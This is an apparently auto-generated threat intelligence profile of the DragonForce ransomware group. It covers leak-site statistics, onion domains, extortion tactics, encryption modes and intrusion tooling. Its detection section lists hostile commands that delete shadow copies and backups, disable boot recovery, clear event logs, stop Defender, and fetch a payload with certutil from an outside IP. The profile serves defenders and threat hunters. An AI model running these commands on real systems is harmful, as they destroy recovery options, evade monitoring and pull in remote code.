# DragonForce - GTI profile

Generated 2026-12-22 from Google Threat Intelligence curated collections.
Matched GTI collection **DragonForce** ($(@{id=threat-actor--d62ce74a-4990-515e-8104-f2aa96debd89; type=collection; links=; attributes=; context_attributes=}.id)), validated against name/alt_names.

| Field | Value |
|---|---|
| GTI name | DragonForce |
| Alt names |  |
| Source region |  |
| Targeted regions | AR; AU; AT; BH; BE; BW; BR; BG; CA; CL; CN; CO; CR; CZ; DK |
| Targeted industries | Defense; Agriculture; Automotive; Chemical; Civil society; Construction; Education; Energy; Finance; Government, Administration; Health; Hospitality; Legal; Manufacturing; News - Media |
| Motivations | @{confidence=crowdsourced; description=; first_seen=; value=Financial Gain; last_seen=} |
| First / last seen | 1702598400 / 1793318400 |
| Counters | files 2; domains 3; ips 0; urls 0; refs 0 |

## Description

*Last Updated: 2026-12-07*
*Disclaimer: This profile was automatically generated using AI from observed data leak site (DLS) telemetry, sensitive-source reporting, reports from Google Threat Intelligence Group (GTIG), and open-source reporting.*

### 1. Executive Summary

DragonForce is a prolific ransomware-as-a-service (RaaS) group whose data leak site (DLS) first emerged in late 2023 (distinct from the unrelated hacktivist group 'DragonForce Malaysia'). In late June 2024, the Russian-speaking actor "dragonforce" advertised the DragonForce RaaS on RAMP and stated that they were recruiting various specialists, such as pentesters or initial access suppliers. The actor advertised multiple features associated with the service and panel and stated that affiliates would receive 80% of any obtained ransom payments while the service operators kept the remaining 20%. GTIG tracks DragonForce-branded ransomware as FIREFLAME and FURYSTORM. Notably, dragonforce also appeared to provide their partners with access to customizable builds of LOCKBIT.BLACK within the admin panel.

Through October 2026, DragonForce has listed 665 victims on their DLS, spanning a variety of industry sectors and regions. The most impacted countries have been the United States, the United Kingdom, Germany, and Canada. Ransom demands scale according to verified annual victim revenue, ranging from several hundred thousand dollars against mid-market commercial firms to upwards of $7,000,000 against high-revenue enterprise retailers and multinational infrastructure providers.

### 2. Observed DLS Telemetry & Operational Metrics

| Metric | Value |
|:---|:---|
| Extortion Brand Name | DragonForce |
| Associated Malware Families | FIREFLAME, FURYSTORM, LOCKBIT.BLACK |
| Total Disclosed Victims | 665 |
| Observed DLS Window | 2023-12-15 to 2026-10-30 (1051 calendar days · 232 active disclosure days, ~2.9 years) |
| Operational Cadence | ~19.2 victims / month (~4.4 victims / week) |
| Peak Activity Surge | 2026-04 with 65 disclosures (9.8% of total volume) |
| Recent Activity Trend | 10 claims in last 30 days of observed activity (ending 2026-10-30, vs 12 prior) |
| Global Breadth | 60 distinct countries impacted |
| Top Targeted Regions | United States (51.9%), United Kingdom (7.2%), Germany (4.4%), Canada (3.8%), Italy (2.9%) |
| Top Targeted Sectors | Construction & Engineering (18.8%), Manufacturing (17.9%), Legal & Professional Services (11.9%), Retail (7.8%), Financial Services (7.8%) |
| Critical Infrastructure Exposure | 18.0% (120 disclosures) across Healthcare, Energy, Finance, and Government |

### 3. Data Leak Site (DLS) Infrastructure

**Total Observed DLS Domains:** 3 (sorted by observed activity window)

| Infrastructure Role | Onion / Clearnet Domain | Observed Activity Window | Operational Status & Notes |
| :--- | :--- | :--- | :--- |
| **Primary DLS Portal** | `xjhmtitnrdrgzw4vmsghirdoo2fk35a3tzj4enlmah4pvehdspydsiyd[.]onion` | 2026-09-07 to 2026-10-30 | Active (26 observed victim disclosures) |
| Historical DLS Mirror | `z3wqggtxft7id3ibr7srivv5gjof5fwg76slewnzwwakjuf3nlhukdid[.]onion` | 2023-12-15 to 2026-08-24 | Historical / Inactive (639 observed victim disclosures) |
| Historical DLS Mirror | `3pktcrcbmssvrnwe5skburdwe2h3v6ibdnn5kbjqihsg6eu6s6b7ryqd[.]onion` | 2023-12-24 to 2023-12-24 | Historical / Inactive mirror |

#### DLS Screenshot (Observation Date: 2026-10-27)

![](https://www.virustotal.com/api/v3/collections/threat-actor--d62ce74a-4990-515e-8104-f2aa96debd89/images/644d4643-3cf1-47e5-b147-25bb4dce9d76)

### 4. Extortion Lifecycle & Pressure Tactics

DragonForce conducts multifaceted extortion campaigns:

1. **Initial Access & Exfiltration**: Intruders deploy open-source backup and command-line synchronization tools (such as `Restic` and scriptable WebDAV/SFTP clients) to stage internal documents, email archives, and corporate databases to external S3-compatible cloud infrastructure.
2. **Access-Controlled Negotiation Portals**: Compromised hosts receive a ransom notification containing a unique victim key or `roomID`. Accessing the Tor negotiation portal initiates an interactive dashboard featuring a real-time countdown timer, file decrypter validation tests (allowing decryption of up to three non-critical files), and a direct payment calculator.
3. **Proof-of-Compromise Packaging**: To substantiate exfiltration claims prior to public disclosure, operators upload directory structure dumps (such as exfiltrated directory listings or indexed exfiltrated directory listings artifacts) displaying corporate file hierarchies, payroll records, and intellectual property paths.
4. **Professionalized Coercion ("Company Data Audit")**: In August 2025, DragonForce rolled out a specialized data analysis service taking up to 23% in supplementary service fees. The cartel analyzes stolen corporate records to synthesize customized extortion call scripts, draft demand letters addressed directly to board executives, and compile pseudo-legal regulatory risk assessments citing GDPR and breach notification fines.
5. **Staged Publication & Media Amplification**: If deadlines expire without payment, victim entries transition through staged disclosure phases on the DLS: publishing sample records, releasing complete raw archives, and publishing audio recordings of negotiation calls or executive outreach attempts to maximize reputational coercion.

### 5. Ecosystem Overlaps

#### Code Family Overlaps

The DragonForce RaaS offering purportedly provided their partners with access to LOCKBIT.BLACK payloads in addition to DragonForce branded ransomware tracked as FIREFLAME and FURYSTORM. Analysis of FIREFLAME indicates it appears to be an expanded version of the CONTI code that was leaked in 2022.
- Both FIREFLAME and CONTI share the same encryption scheme, string and API obfuscation, and command-line arguments.
- The primary difference between the analyzed samples is an embedded configuration in FIREFLAME that is decrypted with ChaCha20. The configuration contains the path to drop the log file, the wallpaper, encrypted extension, list of processes to kill, and ransom note name.
- Unlike CONTI, which solely uses Windows APIs to kill processes, FIREFLAME also uses Rentdrv2 and TrueSight to kill processes.

#### Ecosystem Conflict

In early March 2025, infrastructure used by the RansomHub RaaS went offline. GTIG posited numerous scenarios that could have led to the disruption, including sabotage by DragonForce. In early April 2025, dragonforce posted on the RAMP forum stating that RansomHub was moving to DragonForce infrastructure and indicated a possible partnership. In subsequent posts on the RAMP forum throughout April 2025, dragonforce and the actor "koley", who was previously the operator of RansomHub, were mutually hostile and accused one another of working with unnamed law enforcement authorities. koley also suggested actors including the "dragonforce" were directly or indirectly responsible for the disruption.

### 6. Ransomware Evolution & Cryptographic Architecture

The DragonForce ransomware ecosystem spans multiple operating environments, maintaining dedicated payloads for Windows, Linux, ESXi, BSD, and Network Attached Storage (NAS) architectures. FIREFLAME is a ransomware written in C that impacts Windows environments and is based on the leaked CONTI source code. FURYSTORM is ransomware written in C/C++ that encrypts files on ESXi systems.

#### Binary Architecture & Obfuscation
* **Implementation & Compilers**: Developed in C/C++, compiled as native 32-bit and 64-bit executables, and protected using stack-string construction, ADVObfuscator routines, and bespoke runtime string decryption routines.
* **Execution Coordination**: Employs hardcoded execution mutexes (e.g., `hsfjuukjzloqu28oajh727190`) and integrates with the Windows Restart Manager (`RmGetList`, `RmShutdown`) to gracefully unlock running processes and database handles prior to encryption.

#### Cryptographic Primitives & Performance
* **Encryption Schemes**: Incorporates hybrid stream-cipher cryptography utilizing ChaCha20 (or ChaCha8) for bulk file transformation combined with an asymmetric RSA public key to wrap individual per-file encryption keys.

#### Operational Encryption Modes

* `Full mode (0x24)`: Complete file encryption reserved for compact configuration and script files.
* `Partial mode (0x25)`: Intermittent block encryption targeting massive database files, virtual disk images, and backups to maximize throughput.
* `Header-only mode (0x26)`: Encrypts file headers to rapidly invalidate file signatures and disrupt recovery.
* **Appended File Markers**: Appends a serialized metadata trailer (historically 534 bytes, expanded to 537 bytes in late variants to support a 4-byte encryption ratio field) containing the encrypted session key and mode flags. Encrypted files receive appended extensions including `.dragonforce_encrypted`, `.df_win`, `.locked`, or affiliate-branded strings like `.devman`.

#### Command-Line Execution Controls
Payloads support rich runtime control flags across Windows and ESXi deployments:
* `-safe`: Configures the host to reboot into Safe Mode with networking, executing encryption in an unmonitored state.
* `-wall`: Drops and renders the white background wallpaper (`wallpaper_white.png`), generates desktop icons, and prints ransom demands via network print queues.
* `-del`: Executes self-deletion mechanisms by renaming the executable across 26 iterations prior to unlinking.
* `-paths`: Forces traversal in direct file-system search mode.
* `-vmsvc`: Initiates automated VM discovery on ESXi using `esxcli` and `vim-cmd` routines, terminating running virtual machine processes prior to disk encryption.
* `-h <H> -m <M> -s <S>`: Delays detonation by user-defined hour, minute, and second intervals.
* `-e <M> <X> <Y>`: Defines encryption mode `M` with specific partial ratio parameters `X` and `Y`.
* `-i <threads>`: Overrides worker pool concurrency and thread allocations.

### 7. Observed Intrusion Tradecraft & Tooling

Intrusions deploying DragonForce branded ransomware leverage a diverse toolset across all stages of the intrusion lifecycle:

#### Initial Perimeter Access

* Phishing and spear-phishing with malicious attachments and weaponized archive payloads.
* Exploitation of public-facing edge gateways and perimeter applications.
* **Defense Evasion & BYOVD Warfare**: Intruders deploy Bring Your Own Vulnerable Driver (BYOVD) frameworks leveraging vulnerable signed kernel drivers such as `truesight.sys` and `rentdrv2.sys` to disable kernel callbacks, terminate Endpoint Detection and Response (EDR) agents, and neutralize anti-virus products.
* **Reconnaissance & Active Directory Enumeration**: Rapid deployment of `Advanced IP Scanner`, `PingCastle`, `ADRecon`, and internal port scanners (`delete[.]me` NetScan artifacts).
* **Credential Dumping**: Execution of `Mimikatz`, `Procdump` targeting LSASS memory, and specialized scripts such as `Get-Veeam-Creds.ps1` to extract plaintext credentials from SQL backend stores and backup configurations.
* **Command & Control and Remote Management**: Abuse of commercial RMM platforms including `SimpleHelp`, `AnyDesk`, `TeamViewer`, and `ScreenConnect`, supplemented by `Cobalt Strike` BEACON and `SystemBC` proxy bots.

### 8. Detection Opportunities & Threat Hunting Focus

#### Process Execution & Living-off-the-Land Binaries (LOLBins)

Affiliates heavily utilize Windows management utilities and LOLBins to disable system recovery, wipe volume shadow copies, modify boot configurations, and terminate core services:

```cmd
:: Volume Shadow Copy & Catalog Invalidation
vssadmin.exe delete shadows /all /quiet
wmic.exe shadowcopy delete
wbadmin.exe delete catalog -quiet
wbadmin.exe delete systemstatebackup
wbadmin.exe delete systemstatebackup -keepVersions:3

:: Boot Configuration Tampering for Safe Mode Recovery Suppression
bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures
bcdedit.exe /set {default} recoveryenabled No

:: Forensic Event Log Clearing
wevtutil.exe cl Application
wevtutil.exe cl Security
wevtutil.exe cl System

:: Service & Process Neutralization
taskkill.exe /F /IM notepad.exe
taskkill.exe /F /IM sqlservr.exe
taskkill.exe /F /IM outlook.exe
net stop "Veeam Backup Service"
sc config "WinDefend" start= disabled

# Veeam Credential Extraction via PowerShell
Get-Veeam-Creds.ps1

# Network Staging and C2 Transfers via CertUtil
certutil.exe -urlcache -split -f "hxxp://45[.]135[.]232[.]229/payload.bin" C:\Users\Public\payload.exe
```

#### Execution Mutexes

* `hsfjuukjzloqu28oajh727190`

#### Dropped File Artifacts

* `C:\Users\Public\log.log` (internal infection progress and drive mapping log)
* `C:\Users\Public\icon.ico`
* `C:\Users\Public\wallpaper_white.png`
* `delete[.]me` (transient NetScan utility artifact)

#### Encrypted File Extensions

* `.dragonforce_encrypted`
* `.df_win`
* `.locked`
* `.devman`

#### Ransom Note Filenames

* `readme.txt`
* `Contact Us.txt`
* `e47qfsnz2trbkhnt.devman`


